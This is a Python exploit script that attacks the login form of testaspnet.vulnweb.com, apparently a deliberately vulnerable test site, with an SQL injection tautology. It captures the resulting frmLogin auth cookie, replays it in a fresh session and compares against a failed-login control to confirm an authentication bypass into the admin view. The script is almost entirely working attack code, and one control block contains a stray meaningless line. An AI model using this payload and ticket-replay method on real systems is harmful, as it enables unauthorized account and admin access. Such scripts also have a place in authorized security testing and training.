#!/usr/bin/env python3
"""Decide whether the login.aspx tautology issues a real Forms-auth ticket.

The UI markers differ between anonymous and logged-in views:
  anonymous : "login  signup"
  logged in : "logout  admin  post news"

This script:
  1. records the anonymous fingerprint of several pages
  2. logs in with the tautology and records whether a frmLogin cookie appears
  3. replays ONLY that cookie in a brand-new session (no session id) and checks
     whether the pages switch to the logged-in fingerprint
  4. does the same with an ordinary wrong password as a control
"""
import re

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

BASE = "http://testaspnet.vulnweb.com"
LOGIN = BASE + "/login.aspx"
PAYLOAD = "-1' OR 3*2*1=6 AND 000725=000725 -- "
PAGES = ["/default.aspx", "/about.aspx", "/ReadNews.aspx?id=1", "/Comments.aspx?id=1"]

ANON_MARK = re.compile(r"login\s+signup", re.I)
AUTH_MARK = re.compile(r"logout\s+admin|admin\s+post\s+news", re.I)
LOGIN_FORM = re.compile(r'name="tbUsername"', re.I)


def fingerprint(session, path):
    r = session.get(BASE + path, timeout=30)
    body = r.text
    return {
        "bytes": len(r.content),
        "anon_ui": bool(ANON_MARK.search(re.sub(r"<[^>]+>", " ", body))),
        "auth_ui": bool(AUTH_MARK.search(re.sub(r"<[^>]+>", " ", body))),
        "login_form": bool(LOGIN_FORM.search(body)),
    }


def form_fields(html):
    hidden, buttons = {}, []
    for m in re.finditer(r"<input\b[^>]*>", html, re.I):
        tag = m.group(0)
        n = re.search(r'name="([^"]*)"', tag, re.I)
        v = re.search(r'value="([^"]*)"', tag, re.I)
        t = re.search(r'type="([^"]*)"', tag, re.I)
        if not n:
            continue
        kind = (t.group(1) if t else "text").lower()
        if kind == "hidden":
            hidden[n.group(1)] = v.group(1) if v else ""
        elif kind == "submit":
            buttons.append((n.group(1), v.group(1) if v else "Login"))
    return hidden, buttons


def do_login(user):
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (authcheck2/1.0)"
    page = s.get(LOGIN, timeout=30)
    hidden, buttons = form_fields(page.text)
    data = dict(hidden)
    data["tbUsername"] = user
    data["tbPassword"] = "wrong-password-on-purpose"
    for name, value in buttons:
        data[name] = value
    r = s.post(LOGIN, data=data, timeout=30, allow_redirects=True)
    cookies = {c.name: c.value for c in s.cookies}
    return s, r, cookies


def main():
    anon = requests.Session()
    print("=== 1. ANONYMOUS FINGERPRINT ===")
    base_fp = {}
    for path in PAGES:
        fp = fingerprint(anon, path)
        base_fp[path] = fp
        print("  %-24s %s" % (path, fp))

    print("\n=== 2. LOGIN ATTEMPTS ===")
    s_ctl, r_ctl, c_ctl = do_login("no-such-user@example.com")
    print("  control  : bytes=%d cookies=%s" % (len(r_ctl.content), sorted(c_ctl)))
    s_atk, r_atk, c_atk = do_login(PAYLOAD)
    print("  tautology: bytes=%d cookies=%s" % (len(r_atk.content), sorted(c_atk)))

    ticket = c_atk.get("frmLogin")
    print("\n  frmLogin ticket issued by tautology : %s" % bool(ticket))
    print("  frmLogin ticket issued to control   : %s" % bool(c_ctl.get("frmLogin")))
    if ticket:
        print("  ticket length                       : %d chars" % len(ticket))

    if not ticket:
        print("\nRESULT: no auth ticket -> not an authentication bypass")
        return 1

    print("\n=== 3. REPLAY TICKET ALONE (new session, no session id) ===")
    replay = requests.Session()
    replay.cookies.set("frmLogin", ticket)
    for path in PAGES:
        fp = fingerprint(replay, path)
        before = base_fp[path]
        changed = (fp["auth_ui"] and not before["auth_ui"]) or \
                  (fp["login_form"] and not before["login_form"])
        print("  %-24s %s  changed_from_anon=%s" % (path, fp, changed))

    print("\n=== 3b. CONTROL: cookie jar from the failed login ===")
    if c_ctl.get("frmLogin"):
        print("  control also got a ticket; comparison is not meaningful")
    else:
        ctl_sess = requests.Session()
        for name, value in c_ctl.items():
            c_sess_set = c_sess_set if False else None
        ctl_sess = requests.Session()
        for k, v in c_ctl.items():
            ctl_sess.cookies.set(k, v)
        for path in ["/default.aspx"]:
            print("  %-24s %s" % (path, fingerprint(ctl_sess, path)))

    print("\n=== 4. VERDICT ===")
    home = fingerprint(replay, "/default.aspx")
    ok = bool(ticket) and not c_ctl.get("frmLogin")
    print("  ticket only from injected login : %s" % ok)
    print("  replayed ticket shows admin UI  : %s" % home["auth_ui"])
    print("  replayed ticket hides login form: %s" % (not home["login_form"]))
    if ok and home["auth_ui"]:
        print("  => AUTHENTICATION BYPASS CONFIRMED: forged session reaches the admin view")
        return 0
    print("  => ticket exists but view did not change; treat as needs-validation")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
